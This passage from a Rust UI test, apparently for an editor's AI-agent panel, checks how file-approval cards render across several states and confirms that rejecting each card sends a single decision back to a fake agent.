                        state: FileCheck::Checked(k),
                        refused: Some(at),
                    }
                },
                true,
                false,
                true,
                true,
            ),
        ];
        let last = states.len() - 1;
        for (n, (file, block, check, show_it, repeat)) in states.into_iter().enumerate() {
            let id = format!("s{n}");
            let mut c = file_card(&id, 1, file);
            c.repeat_allowed = repeat;
            c.expected = (n % 2 == 1).then(|| "exit code 0".into());
            fake.send(AgentEvent::Approval(c));
            cx.run_until_parked();
            let i = agent_tab(&ws, cx);
            show(&ws, i, cx);
            let drawn = |sel, cx: &mut VisualTestContext| cx.debug_bounds(sel).is_some();
            assert_eq!(drawn("agent-file", cx), block, "{n}: the block");
            assert_eq!(drawn("agent-file-check", cx), check, "{n}: Check the file");
            assert_eq!(drawn("agent-file-show", cx), show_it, "{n}: Show the file");
            assert_eq!(drawn("agent-repeat-open", cx), repeat, "{n}: repeating");
            assert!(!drawn("agent-blocked", cx), "{n}: it can be decided");
            assert_eq!(drawn("agent-file-refused", cx), n == last - 1, "{n}");
            if n == last {
                assert!(drawn("agent-file-old-path", cx), "a row of its own");
                click("agent-file-show", cx);
                let viewer = cx.debug_bounds("agent-file-viewer").expect("the viewer");
                let rows = cx.debug_bounds("agent-file-rows").expect("its rows");
                assert!(rows.size.height > viewer.size.height * 0.5, "{rows:?}");
                press(cx, "escape");
            }
            click("agent-reject", cx);
            assert_eq!(
                count(&fake, |c| matches!(c, Call::Decide(r, ..) if *r == id)),
                1,
                "{n}"
            );
        }
    }
}
